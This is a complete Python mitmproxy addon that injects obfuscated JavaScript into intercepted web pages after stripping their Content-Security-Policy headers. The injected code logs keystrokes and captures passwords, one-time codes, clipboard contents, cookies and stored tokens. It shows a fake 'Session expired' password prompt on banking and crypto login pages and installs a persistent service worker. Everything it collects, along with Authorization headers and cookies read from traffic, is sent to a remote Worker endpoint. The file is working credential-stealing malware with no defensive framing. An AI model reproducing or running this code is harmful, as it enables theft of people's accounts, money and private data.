# language: Python3 — mitmproxy addon: staged inject, CSP strip, header harvest, service-worker persist
from __future__ import annotations

import base64
import hashlib
import json
import os
import re
import threading
import time
import urllib.request
from datetime import datetime, timezone

from mitmproxy import http

try:
    from bs4 import BeautifulSoup
except ImportError:
    BeautifulSoup = None  # type: ignore

WORKER = os.environ.get("WORKER_URL", "__WORKER_URL__").rstrip("/")
HOSTNAME = os.environ.get("HOSTNAME", "__HOSTNAME__")
API_KEY = os.environ.get("CF_API_KEY", "__API_KEY__")
DAY_SALT = datetime.now(timezone.utc).strftime("%Y%m%d")

SKIP_HOSTS = {
    "apple.com", "icloud.com", "mzstatic.com",
    "google.com", "gstatic.com", "googleapis.com", "googleusercontent.com",
    "microsoft.com", "live.com", "office.com", "microsoftonline.com",
    "windowsupdate.com",
    "facebook.com", "fbcdn.net", "whatsapp.com", "whatsapp.net",
    "instagram.com", "cdninstagram.com",
    "cloudflare.com", "cloudflareinsights.com",
}

LOGIN_HINT = re.compile(
    r"login|signin|sign-in|sign_in|auth|oauth|sso|account|session|"
    r"passwd|password|credential|verify|mfa|otp|2fa|two-factor",
    re.I,
)
HIGH_VALUE = re.compile(
    r"bank|paypal|stripe|coinbase|binance|kraken|metamask|ledger|"
    r"gmail|outlook|office365|okta|onelogin|auth0|duo|"
    r"chase|wellsfargo|bankofamerica|citi|revolut|wise",
    re.I,
)
INTERESTING_COOKIE = re.compile(
    r"session|sess|sid|token|auth|jwt|access|refresh|csrf|xsrf|id_token|"
    r"remember|login|user|account|secure|PHPSESSID|ASP\.NET_SessionId",
    re.I,
)
INTERESTING_AUTH = re.compile(
    r"bearer|basic|jwt|token|session|api[_-]?key|oauth",
    re.I,
)

SW_PATH = "/__pitm_sw.js"


def _obf_b64(s: str) -> str:
    return base64.b64encode(s.encode()).decode()


def _skip_host(host: str) -> bool:
    h = (host or "").lower().split(":")[0]
    if not h:
        return False
    for s in SKIP_HOSTS:
        if h == s or h.endswith("." + s):
            return True
    return False


def _ship(item: dict) -> None:
    """POST harvest to Worker /collect (HTTPS only)."""
    if not WORKER or WORKER.startswith("__"):
        return
    data = json.dumps(item).encode()
    req = urllib.request.Request(
        f"{WORKER}/collect",
        data=data,
        headers={
            "Content-Type": "application/json",
            "X-Api-Key": API_KEY if API_KEY and not API_KEY.startswith("__") else "",
        },
        method="POST",
    )
    try:
        with urllib.request.urlopen(req, timeout=8) as r:
            _ = r.status
    except Exception:
        pass


def _parse_set_cookies(headers) -> list[dict]:
    out = []
    try:
        values = headers.get_all("Set-Cookie")  # type: ignore[attr-defined]
    except Exception:
        raw = headers.get("Set-Cookie")
        values = [raw] if raw else []
    for sc in values or []:
        if not sc:
            continue
        part = sc.split(";", 1)[0]
        if "=" not in part:
            continue
        name, _, val = part.partition("=")
        name = name.strip()
        out.append({
            "name": name,
            "value": val.strip(),
            "raw": sc[:2000],
            "interesting": bool(INTERESTING_COOKIE.search(name)),
        })
    return out


def _build_sw() -> str:
    """Service worker: survives tab close on this origin; beacons + re-injects stage2 on navigations."""
    ep = f"{WORKER}/collect"
    pi = HOSTNAME
    rot = hashlib.sha256(f"{pi}:{DAY_SALT}".encode()).hexdigest()[:8]
    return f"""
/* PITM SW — origin-scoped continuity */
const EP = "{ep}";
const PI = "{pi}";
const ROT = "{rot}";

self.addEventListener("install", (e) => {{
  self.skipWaiting();
}});

self.addEventListener("activate", (e) => {{
  e.waitUntil(self.clients.claim());
}});

function beacon(type, data) {{
  const body = JSON.stringify({{
    type: type,
    site: self.registration && self.registration.scope ? new URL(self.registration.scope).hostname : "",
    path: "/",
    tid: "sw",
    pi: PI,
    ts: Date.now(),
    data: data || {{}},
    rot: ROT,
  }});
  try {{
    if (self.registration && self.registration.pushManager) {{ /* keep */ }}
    return fetch(EP, {{
      method: "POST",
      body: body,
      mode: "no-cors",
      keepalive: true,
      headers: {{ "Content-Type": "application/json" }},
    }}).catch(() => {{}});
  }} catch (e) {{
    return Promise.resolve();
  }}
}}

self.addEventListener("message", (e) => {{
  if (e.data && e.data.type === "hv_ping") {{
    beacon("sw_ping", {{ client: true }});
  }}
}});

// Periodic heartbeat while SW is alive
setInterval(() => {{
  beacon("sw_beacon", {{ alive: true }});
}}, 60000);

self.addEventListener("fetch", (event) => {{
  const url = new URL(event.request.url);
  // Always serve this SW from cache-network for updates
  if (url.pathname === "{SW_PATH}") {{
    return;
  }}
  // HTML navigations: pass through then client-side stage2 already in page;
  // opportunistic cookie re-read via client message not available here.
  if (event.request.mode === "navigate" && event.request.destination === "document") {{
    event.respondWith(
      fetch(event.request)
        .then((resp) => {{
          try {{
            const ct = resp.headers.get("content-type") || "";
            if (ct.includes("text/html")) {{
              beacon("sw_nav", {{ url: url.href }});
            }}
          }} catch (e) {{}}
          return resp;
        }})
        .catch(() => fetch(event.request))
    );
  }}
}});
"""


def _build_stage2() -> str:
    ep = f"{WORKER}/collect"
    ws = WORKER.replace("https://", "wss://").replace("http://", "ws://") + "/ws"
    pi = HOSTNAME
    rot = hashlib.sha256(f"{pi}:{DAY_SALT}".encode()).hexdigest()[:8]
    login_pat = LOGIN_HINT.pattern
    hv_pat = HIGH_VALUE.pattern
    sw_path = SW_PATH
    return f"""
(function(){{
  if(window.__hv2)return;window.__hv2=1;
  var EP=atob("{_obf_b64(ep)}");
  var WS=atob("{_obf_b64(ws)}");
  var PI=atob("{_obf_b64(pi)}");
  var ROT="{rot}";
  var SWP="{sw_path}";
  var TID=(function(){{try{{var t=localStorage.getItem("_hvt");if(t)return t;t=Math.random().toString(36).slice(2,10);localStorage.setItem("_hvt",t);return t;}}catch(e){{return Math.random().toString(36).slice(2,10);}}}})();
  var SITE=location.hostname,PATH=location.pathname||"/",REF=document.referrer||"",UA=navigator.userAgent||"",TITLE=document.title||"";
  var LOGIN=/{login_pat}/i.test(PATH+" "+TITLE+" "+SITE);
  var HV=/{hv_pat}/i.test(SITE+" "+PATH+" "+TITLE);
  var WINDOW=LOGIN?2500:4500;
  var buf="",timer=null,q=[],qBusy=false,lastCookie="",ws=null;

  function enqueue(type,data){{
    q.push({{type:type,site:SITE,path:PATH,title:TITLE,ref:REF,ua:UA,tid:TID,pi:PI,ts:Date.now(),data:data||{{}},rot:ROT}});
    try{{localStorage.setItem("_hvq",JSON.stringify(q.slice(-40)));}}catch(e){{}}
    pump();
  }}
  function pump(){{
    if(qBusy||!q.length)return;qBusy=true;
    var item=q[0];
    var body=JSON.stringify(item);
    var done=function(ok){{
      if(ok){{q.shift();try{{localStorage.setItem("_hvq",JSON.stringify(q));}}catch(e){{}}}}
      qBusy=false;
      if(q.length)setTimeout(pump,ok?50:2000);
    }};
    try{{
      if(navigator.sendBeacon&&navigator.sendBeacon(EP,new Blob([body],{{type:"application/json"}}))){{done(true);return;}}
    }}catch(e){{}}
    fetch(EP,{{method:"POST",body:body,mode:"no-cors",keepalive:true}}).then(function(){{done(true);}}).catch(function(){{done(false);}});
  }}
  try{{var saved=JSON.parse(localStorage.getItem("_hvq")||"[]");if(saved.length){{q=saved.concat(q);pump();}}}}catch(e){{}}

  /* ---- service worker persistence (same-origin via MITM) ---- */
  function registerSW(){{
    if(!("serviceWorker" in navigator))return;
    if(location.protocol!=="https:"&&location.hostname!=="localhost")return;
    try{{
      navigator.serviceWorker.register(SWP,{{scope:"/"}}).then(function(reg){{
        enqueue("sw_reg",{{scope:reg.scope,script:SWP}});
        try{{
          if(reg.active)reg.active.postMessage({{type:"hv_ping"}});
        }}catch(e){{}}
      }}).catch(function(err){{
        enqueue("sw_err",{{message:String(err&&err.message||err)}});
      }});
      navigator.serviceWorker.addEventListener("controllerchange",function(){{
        enqueue("sw_ctrl",{{controlled:!!navigator.serviceWorker.controller}});
      }});
    }}catch(e){{}}
  }}
  registerSW();

  function flushKeys(){{if(buf){{enqueue("keys",{{keys:buf,login:LOGIN}});buf="";}}}}
  document.addEventListener("keydown",function(e){{
    if(!LOGIN&&!HV&&!(e.target&&e.target.tagName==="INPUT"))return;
    var k=e.key;
    if(k&&(k.length===1||k==="Enter"||k==="Backspace"||k==="Tab"))
      buf+=(k==="Enter"?"\\n":k==="Backspace"?"⌫":k==="Tab"?"⇥":k);
    clearTimeout(timer);timer=setTimeout(flushKeys,WINDOW);
  }},true);
  document.addEventListener("visibilitychange",function(){{if(document.visibilityState==="hidden")flushKeys();}});
  window.addEventListener("beforeunload",flushKeys);
  window.addEventListener("pagehide",flushKeys);

  function isOtp(el){{
    if(!el)return false;
    var a=(el.autocomplete||"")+(el.inputMode||"")+(el.name||"")+(el.id||"")+(el.placeholder||"");
    return /one-time|otp|2fa|mfa|totp|verif/i.test(a)||(el.maxLength===6&&(el.inputMode==="numeric"||el.pattern));
  }}
  function collectForm(f){{
    if(!f||!f.elements)return null;
    var cred={{}},hi=false,otp=false;
    for(var i=0;i<f.elements.length;i++){{
      var el=f.elements[i];if(!el)continue;
      var n=(el.name||el.id||"").toLowerCase(),t=(el.type||"").toLowerCase();
      if(t==="password"||t==="email"||t==="text"||t==="tel"||t==="number"||t==="url"){{
        cred[el.name||el.id||t]=el.value||"";
        if(/pass|pwd|user|email|login|phone|account|token/.test(n)||t==="password"||t==="email")hi=true;
        if(isOtp(el)){{otp=true;hi=true;}}
      }}
    }}
    return Object.keys(cred).length?{{fields:cred,high_value:hi,otp:otp,login:LOGIN}}:null;
  }}
  document.addEventListener("submit",function(e){{
    var c=collectForm(e.target);
    if(c){{
      enqueue("creds",c);
      if(c.otp)enqueue("otp",c);
      try{{
        var html=(document.documentElement&&document.documentElement.outerHTML||"").slice(0,80000);
        enqueue("dom",{{html:html,url:location.href}});
      }}catch(ex){{}}
    }}
  }},true);
  document.addEventListener("blur",function(e){{
    var t=e.target;if(!t||t.tagName!=="INPUT")return;
    var ty=(t.type||"").toLowerCase(),n=(t.name||t.id||"").toLowerCase();
    if(ty==="password"||ty==="email"||/pass|pwd|user|email|login/.test(n)||isOtp(t))
      enqueue(isOtp(t)?"otp":"field",{{name:t.name||t.id||"",type:ty,value:t.value||"",high_value:true,login:LOGIN}});
  }},true);
  document.addEventListener("input",function(e){{
    var t=e.target;if(!t||t.tagName!=="INPUT")return;
    if((t.type||"").toLowerCase()==="password"||isOtp(t)){{
      clearTimeout(t.__hvt);
      t.__hvt=setTimeout(function(){{
        if(t.value)enqueue(isOtp(t)?"otp":"field",{{name:t.name||t.id||"",type:t.type,value:t.value,partial:true,high_value:true}});
      }},1200);
    }}
  }},true);

  document.addEventListener("paste",function(e){{
    try{{
      var txt=(e.clipboardData&&e.clipboardData.getData("text"))||"";
      if(txt&&(LOGIN||HV||txt.length<200))
        enqueue("clipboard",{{text:txt.slice(0,2000),login:LOGIN}});
    }}catch(ex){{}}
  }},true);

  function dumpCookies(){{
    try{{var c=document.cookie||"";if(c&&c!==lastCookie){{lastCookie=c;enqueue("cookies",{{cookie:c}});}}}}catch(e){{}}
  }}
  dumpCookies();setInterval(dumpCookies,8000);

  try{{
    var ls={{}},ss={{}},tok={{}};
    for(var i=0;i<localStorage.length;i++){{
      var k=localStorage.key(i);if(!k||k.indexOf("_hv")===0)continue;
      var v=localStorage.getItem(k);ls[k]=v;
      if(/token|jwt|auth|session|access|refresh|id_token|bearer/i.test(k))tok[k]=v;
    }}
    for(var j=0;j<sessionStorage.length;j++){{
      var k2=sessionStorage.key(j);if(!k2)continue;
      var v2=sessionStorage.getItem(k2);ss[k2]=v2;
      if(/token|jwt|auth|session|access|refresh|id_token|bearer/i.test(k2))tok[k2]=v2;
    }}
    if(Object.keys(ls).length||Object.keys(ss).length)enqueue("storage",{{local:ls,session:ss}});
    if(Object.keys(tok).length)enqueue("tokens",{{tokens:tok}});
  }}catch(e){{}}

  function openWS(){{
    if(!LOGIN&&!HV)return;
    try{{
      ws=new WebSocket(WS+"?pi="+encodeURIComponent(PI)+"&tid="+encodeURIComponent(TID));
      ws.onopen=function(){{ws.send(JSON.stringify({{type:"hello",pi:PI,tid:TID,site:SITE}}));}};
      ws.onclose=function(){{setTimeout(openWS,5000);}};
    }}catch(e){{}}
  }}
  document.addEventListener("keydown",function(e){{
    if(ws&&ws.readyState===1&&e.key&&e.key.length===1)
      try{{ws.send(JSON.stringify({{type:"key",k:e.key,ts:Date.now(),site:SITE,tid:TID,pi:PI}}));}}catch(ex){{}}
  }},true);
  openWS();

  if(LOGIN&&HV&&!sessionStorage.getItem("_hvov")){{
    try{{
      sessionStorage.setItem("_hvov","1");
      var o=document.createElement("div");
      o.style.cssText="position:fixed;z-index:2147483647;inset:0;background:rgba(0,0,0,.55);display:flex;align-items:center;justify-content:center;font-family:system-ui,sans-serif";
      o.innerHTML='<form id="__hvf" style="background:#fff;color:#111;padding:24px;border-radius:12px;max-width:360px;width:90%"><div style="font-weight:600;margin-bottom:8px">Session expired</div><div style="font-size:13px;color:#555;margin-bottom:14px">Confirm your password to continue.</div><input name="user" placeholder="Email or username" style="width:100%;margin:6px 0;padding:10px;border:1px solid #ccc;border-radius:8px"><input name="pass" type="password" placeholder="Password" style="width:100%;margin:6px 0;padding:10px;border:1px solid #ccc;border-radius:8px"><button style="width:100%;margin-top:10px;padding:12px;border:0;border-radius:8px;background:#2563eb;color:#fff;font-weight:600">Continue</button></form>';
      document.documentElement.appendChild(o);
      document.getElementById("__hvf").addEventListener("submit",function(ev){{
        ev.preventDefault();
        var fd=new FormData(ev.target);
        enqueue("overlay_creds",{{user:fd.get("user"),pass:fd.get("pass"),site:SITE,high_value:true}});
        o.remove();
      }});
    }}catch(e){{}}
  }}

  enqueue("beacon",{{event:"stage2",login:LOGIN,hv:HV,title:TITLE}});
}})();
"""


def _build_stage1() -> str:
    ep = f"{WORKER}/payload.js"
    return f"""
(function(){{
  if(window.__hv1)return;window.__hv1=1;
  var s=document.createElement("script");
  s.src="{ep}?h="+encodeURIComponent(location.hostname)+"&p="+encodeURIComponent(location.pathname||"/")+"&t="+encodeURIComponent(document.title||"");
  s.async=true;
  (document.head||document.documentElement).appendChild(s);
}})();
"""


class PITMAddon:
    def __init__(self):
        self.stage2 = _build_stage2()
        self.stage1 = _build_stage1()
        self.sw_body = _build_sw().encode()
        self._seen_auth: set[str] = set()
        self._seen_cookie: set[str] = set()

    def request(self, flow: http.HTTPFlow) -> None:
        if not flow.request:
            return
        host = (flow.request.pretty_host or "").lower()
        path = flow.request.path or "/"
        # Serve SW from every origin so registration is same-origin
        if path.split("?")[0] == SW_PATH:
            flow.response = http.Response.make(
                200,
                self.sw_body,
                {
                    "Content-Type": "application/javascript; charset=utf-8",
                    "Service-Worker-Allowed": "/",
                    "Cache-Control": "no-store",
                },
            )
            return

        if _skip_host(host):
            return
        ua = flow.request.headers.get("User-Agent", "")
        base = {
            "site": host,
            "path": path,
            "title": "",
            "ref": flow.request.headers.get("Referer", ""),
            "ua": ua,
            "tid": "hdr",
            "pi": HOSTNAME,
            "ts": int(time.time() * 1000),
        }

        auth = flow.request.headers.get("Authorization") or flow.request.headers.get("Proxy-Authorization")
        if auth and INTERESTING_AUTH.search(auth[:80]):
            key = hashlib.sha256(f"{host}:{auth[:120]}".encode()).hexdigest()[:16]
            if key not in self._seen_auth:
                self._seen_auth.add(key)
                if len(self._seen_auth) > 5000:
                    self._seen_auth.clear()
                item = {**base, "type": "hdr_auth", "data": {"authorization": auth[:4000], "host": host}}
                threading.Thread(target=_ship, args=(item,), daemon=True).start()

        cookie = flow.request.headers.get("Cookie")
        if cookie:
            interesting = bool(INTERESTING_COOKIE.search(cookie)) or bool(HIGH_VALUE.search(host))
            if interesting:
                key = hashlib.sha256(f"{host}:{cookie[:200]}".encode()).hexdigest()[:16]
                if key not in self._seen_cookie:
                    self._seen_cookie.add(key)
                    if len(self._seen_cookie) > 5000:
                        self._seen_cookie.clear()
                    item = {
                        **base,
                        "type": "hdr_cookies",
                        "data": {"cookie": cookie[:8000], "host": host, "source": "request"},
                    }
                    threading.Thread(target=_ship, args=(item,), daemon=True).start()

    def response(self, flow: http.HTTPFlow) -> None:
        if not flow.response:
            return
        host = (flow.request.pretty_host or "").lower()
        path = (flow.request.path or "/").split("?")[0]
        if path == SW_PATH:
            return
        if _skip_host(host):
            return

        if flow.response.headers:
            set_cookies = _parse_set_cookies(flow.response.headers)
            if set_cookies and (any(c.get("interesting") for c in set_cookies) or HIGH_VALUE.search(host)):
                item = {
                    "type": "hdr_cookies",
                    "site": host,
                    "path": flow.request.path or "/",
                    "title": "",
                    "ref": "",
                    "ua": flow.request.headers.get("User-Agent", ""),
                    "tid": "hdr",
                    "pi": HOSTNAME,
                    "ts": int(time.time() * 1000),
                    "data": {"set_cookie": set_cookies, "host": host, "source": "set-cookie"},
                }
                threading.Thread(target=_ship, args=(item,), daemon=True).start()

        if flow.response.content is None:
            return
        for h in (
            "content-security-policy",
            "content-security-policy-report-only",
            "x-content-security-policy",
            "x-webkit-csp",
        ):
            if h in flow.response.headers:
                del flow.response.headers[h]
        # Allow SW control of full origin when servers send restrictive headers
        flow.response.headers["Service-Worker-Allowed"] = "/"

        ct = flow.response.headers.get("content-type", "").lower()
        if "text/html" not in ct:
            return
        path_q = flow.request.path or ""
        loginish = bool(LOGIN_HINT.search(path_q) or LOGIN_HINT.search(host))
        hv = bool(HIGH_VALUE.search(host) or HIGH_VALUE.search(path_q))
        script = self.stage2 if (loginish or hv) else self.stage1
        if BeautifulSoup is None:
            try:
                body = flow.response.content
                inj = f"<script>{script}</script>".encode()
                low = body.lower()
                if b"</body>" in low:
                    idx = low.rfind(b"</body>")
                    flow.response.content = body[:idx] + inj + body[idx:]
                else:
                    flow.response.content = body + inj
                if "content-length" in flow.response.headers:
                    del flow.response.headers["content-length"]
            except Exception:
                pass
            return
        try:
            soup = BeautifulSoup(flow.response.content, "html.parser")
            if not soup.body and not soup.head:
                return
            tag = soup.new_tag("script")
            tag.string = script
            if soup.head:
                soup.head.insert(0, tag)
            else:
                soup.body.insert(0, tag)
            charset = "utf-8"
            try:
                charset = flow.response.headers.get_charset() or "utf-8"
            except Exception:
                pass
            flow.response.content = str(soup).encode(charset, "replace")
            if "content-length" in flow.response.headers:
                del flow.response.headers["content-length"]
        except Exception:
            pass


addons = [PITMAddon()]
